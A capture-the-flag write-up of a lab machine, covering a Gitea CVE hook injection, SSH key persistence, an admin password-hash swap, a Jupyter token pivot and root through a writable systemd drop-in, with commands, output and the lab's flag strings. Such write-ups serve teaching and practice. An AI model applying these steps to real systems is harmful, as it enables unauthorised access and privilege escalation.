## The box

Corvantis is a hard Linux machine. A company estate with a static site on port 80 behind nginx and a Gitea instance on port 3000. The chain is a real CVE in Gitea, a database write to take the admin seat, a token on the internal Jupyter, and a systemd drop-in evaluated as root. On this replay build the machine had been reworked: the Jupyter server moved to a different user, the flag files got renamed, and the root path became a docker systemctl shim with a documented privesc hole.

## Recon

Port 80 serves the corporate site. Port 3000 is Gitea 1.27.0 with open registration, which put CVE-2026-60004 in range.

```bash
$ nmap -Pn -p- --min-rate 2000 -T4 10.10.97.238
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
3000/tcp open  ppp
$ curl -s http://10.10.97.238:3000/ | grep -o "Version: [0-9.]*"
Version: 1.27.0
```

![registering on the Gitea instance](images/corvantis/gitea_register_filled.png)

## CVE-2026-60004, diffpatch git hook injection

The bug is in how Gitea processes diff patch uploads: an attacker controlled diff can inject files at git-relative paths like hooks/post-index-change, and when the repository index changes, the hook runs as the git user. Creating a repo and pushing a crafted diffpatch is the whole exploit:

```bash
$ python3 solve_60004.py
create: 201
patch1: 201
patch2: 201
$ ssh -i corvantis_pwn git@10.10.97.238 id
uid=998(git) gid=998(git) groups=998(git)
```

The planted hook appends my SSH key to the git user's authorized_keys, which is the persistence move that opens the box up.

## Gitea admin from the filesystem

The git user owns the Gitea data directory, including the SQLite database. The marcus account is the instance admin. Swapping his bcrypt hash for one I generate gives a clean admin login, and the admin seat confirms the layout:

```bash
$ python3 swap_pw.py
updated
$ # login as marcus -> admin panel
```

![logged in as marcus, the Gitea admin](images/corvantis/gitea_marcus_profile.png)

## Jupyter as sarah

Enumeration shows a Jupyter Lab server bound to 127.0.0.1:8888, running as the sarah user, seeded with a static token. An SSH tunnel from the git account brings it to my side, and the token opens the lab UI. The file browser roots at /, so the whole filesystem is readable as sarah, and the built in terminal is a shell:

```bash
$ ssh -i corvantis_pwn -L 18888:127.0.0.1:8888 -f -N git@10.10.97.238
$ curl -s -X POST http://127.0.0.1:18888/login?next=%2Flab \
    --data-urlencode "password=d3pthsc4n_jup1t3r_t0k3n_2026"
HTTP/1.1 302 -> /lab
```

![the JupyterLab UI open with sarah's token](images/corvantis/jupyter_lab.png)

## Root, the docker systemctl shim

sarah's sudoers entry allows exactly one thing: systemctl restart on ml-pipeline. The box runs supervisord as PID 1, so systemctl is a 1.1KB docker shim, and the shim's own comments admit what it is: it evaluates ExecStartPre lines from /etc/systemd/system/ml-pipeline.service.d/*.conf as root. That directory is group writable by ml-team, and sarah is in ml-team. The drop-in writes the root flag to a readable file, then the restart fires it:

```bash
$ printf 'ExecStartPre=/bin/sh -c "cat /root/proof.txt > /tmp/rf; chmod 644 /tmp/rf"\n' \
    > /etc/systemd/system/ml-pipeline.service.d/override.conf
$ sudo systemctl restart ml-pipeline
[ml-pipeline] Training cycle started at Sun Dec 13 16:41:33 UTC 2026
[ml-pipeline] Training complete
$ cat /tmp/rf
nestcon{corvantis_root_e7291dfe83c2}
```

![the drop-in evaluated by the systemctl shim and the root flag](images/corvantis/t4_root.png)

On this rebuild the user stage sits in marcus's home as local.txt instead of the original user.txt, so the same drop-in reads that too:

```bash
$ cat /tmp/uf
nestcon{corvantis_user_fd660ab5c19b}
```

The Gitea CVE to root path is the spine of the box, and the rebuild only changed the furniture around it.
